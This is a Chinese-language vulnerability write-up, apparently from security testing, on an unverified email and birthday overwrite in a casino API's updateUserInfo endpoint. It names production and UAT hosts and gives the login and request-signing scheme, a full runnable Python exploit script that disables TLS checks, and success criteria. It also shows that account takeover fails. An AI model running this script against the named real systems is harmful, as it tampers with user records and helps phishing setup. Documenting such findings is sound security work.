# casino-api /api/center/user/updateUserInfo —— columnName 列白名单直写资料字段（email / birthday 无验证绑定）

## 0. 一句话
玩家中心把「改资料」做成通用的 `columnName=xxx&value=yyy` 写入器，列白名单包含 `email`、`birthday`，
写入不做归属验证；持任一合法会话就能把任意邮箱/生日覆盖到本人资料并持久化。
账号/找回标识仍是手机号，所以**不等于**他人账号接管（证否见 §5）。

## 1. 前置
- 一个合法会话：`POST /api/center/login` 返回 `data.token` + `data.secretKey` + `data.userId`。
  - body：`{"account":"<手机号>","password":"<md5(明文+固定盐)>","device":{"udid":"<任意>","platform":3,"channel":"<渠道号>"}}`
  - uat 环境可用 `/api/center/nootp/register` 免 OTP 自建账号，无需真实用户。
- 签名（登录本身不签，资料接口要签）：
  ```
  r = md5( token + secretKey + time + urlStr + md5(body) )
  time   = 毫秒时间戳（字符串）
  urlStr = query 串原文，如 "columnName=email&value=a%40example.com"；无 query 时为空串 ""
  body   = 实际发送的 JSON 原文（建议 separators=(',',':')，与签名用同一份字节）
  ```
  头：`token` / `time` / `r`，`Content-Type: application/json`。
- 生产同构：`https://casino-api.bangbet.com/api/center/user/updateUserInfo`
  实测环境：`https://uat-casino-api.pocketcoins.co/api/center/user/updateUserInfo`
- 有系统代理的机器必须直连（curl `--noproxy '*'` / requests `trust_env=False`）。

## 2. 请求模板（写 email）
```
POST /api/center/user/updateUserInfo?columnName=email&value=<urlencode后邮箱> HTTP/1.1
Host: <env>-casino-api.<vendor>.co
Content-Type: application/json; charset=utf-8
token: <data.token>
time: <毫秒>
r: md5(token+secretKey+time+"columnName=email&value=..."+md5(body))

{"columnName":"email","value":"arx9932av5ih1@example.com"}
```
回：`200 {"result":1,"info":null,"data":true,"arrs":null,"success":true}`

## 3. 完整可跑脚本
```python
#!/usr/bin/env python3
# 用法:
#   python3 casino_api_updateuserinfo_email_birthday.py \
#     --host https://uat-casino-api.pocketcoins.co \
#     --account 254700000000 --password-md5 <md5(明文+盐)> \
#     --column email --value demo@example.com [--udid arx9951]
import argparse, hashlib, json, ssl, time, urllib.parse, urllib.request

CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE

def send(host, path, raw: bytes, headers=None):
    req = urllib.request.Request(host + path, data=raw, method='POST',
        headers={'Content-Type': 'application/json; charset=utf-8', **(headers or {})})
    with urllib.request.urlopen(req, timeout=25, context=CTX) as r:
        body = r.read().decode() or '{}'
    try:
        return json.loads(body)
    except Exception:
        return {'_raw': body}

def sign(token, secret, url_str, raw):
    t = str(int(time.time() * 1000))
    r = hashlib.md5((token + secret + t + url_str +
                     hashlib.md5(raw).hexdigest()).encode()).hexdigest()
    return {'token': token, 'time': t, 'r': r}

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--host', required=True)
    ap.add_argument('--account', required=True)
    ap.add_argument('--password-md5', required=True)
    ap.add_argument('--udid', default='arx0001')
    ap.add_argument('--column', default='email')
    ap.add_argument('--value', required=True)
    a = ap.parse_args()

    # 1) 登录（无签名头）
    login_body = {'account': a.account, 'password': a.password_md5,
                  'device': {'udid': a.udid}, 'platform': 3, 'channel': 'KSWVVSYS'}
    d = send(a.host, '/api/center/login',
             json.dumps(login_body, separators=(',', ':')).encode())
    print('[login]', d)
    token, secret = d['data']['token'], d['data']['secretKey']

    # 2) 写资料列
    qs = 'columnName=%s&value=%s' % (a.column, urllib.parse.quote(a.value, safe='@:'))
    raw = json.dumps({'columnName': a.column, 'value': a.value},
                     separators=(',', ':')).encode()
    d = send(a.host, '/api/center/user/updateUserInfo?' + qs, raw,
             sign(token, secret, qs, raw))
    print('[update]', d)

    # 3) 回读确认落库
    raw2 = b'{"platform":3}'
    d = send(a.host, '/api/center/user/getUserInfo', raw2,
             sign(token, secret, '', raw2))
    print('[getUserInfo]', json.dumps(d.get('data', {}), ensure_ascii=False)[:400])

if __name__ == '__main__':
    main()
```

## 4. 判据
1. `update` 回 `result:1` + `data:true`（不是 1025 / result:0）。
2. `getUserInfo` 的 `data.<column>` 等于提交值 → 真实落库，不是只回包成功。
3. 换一个新 `udid` 重新 `login` 拿全新 token，再 `getUserInfo` 仍是同值 → 跨会话持久，不是会话内缓存。
4. 写第二个列 `birthday=15/01/1990` 同样成功 → 证明是列白名单整体放行，不是单列特例。

## 5. 边界 / 已证否（重要，别把它当接管）
- `birthday` 只吃 `DD/MM/YYYY`：`1990-01-15` → `{"result":1025,"info":"Invalid  bitrhday."}`。
- 该邮箱作账号标识：
  - `POST /api/center/findPassword {"account":"<邮箱>"}` → `1005 "Phone number not registered."`
  - `POST /api/center/login {"account":"<邮箱>",...}` → `1005`
  - `POST /api/center/checkUsername {"account":"<邮箱>"}` → `104 "Illegal operation 104."`
  - 与随机串 `zz9notanaccount` 的回包逐字节相同；自建手机号 `checkUsername` → `1006`（已注册）。
  ⇒ 账号体系以手机号为唯一标识与找回标识，「无验证绑邮箱 → 邮箱找回 → 接管他人」链条不成立。
- 前端 bundle 内不存在任何邮箱验证/发信端点，故也不存在「先验证再绑定」的分支。
- 与「`r` 签名不校验」类缺陷叠加时的真实用法：仅凭泄漏的 `token`（不必知道 `secretKey`）即可改本人 email/birthday，价值在于资料字段被无验证覆盖（钓鱼邮箱前置、客服话术、后续洗资料），不是账号接管。

## 6. 失败常见原因
| 现象 | 原因 |
|---|---|
| `result:0` / 403 | `r` 算错：`urlStr` 必须与实际发送的 query 完全一致（含编码、参数顺序）；`time` 必须毫秒字符串；body 必须与签名用的同一份字节 |
| `1025 Invalid  bitrhday.` | birthday 格式不是 DD/MM/YYYY |
| `1005` | 把 email 当 account 用了（本系统只认手机号） |
| 登录 1016 | 该账号已被锁（错误密码 3 次 10 分钟硬锁），换自建号或等锁过期 |
| 全部超时/502 | 走了系统代理，加 `--noproxy '*'`（curl）或 `trust_env=False`（requests） |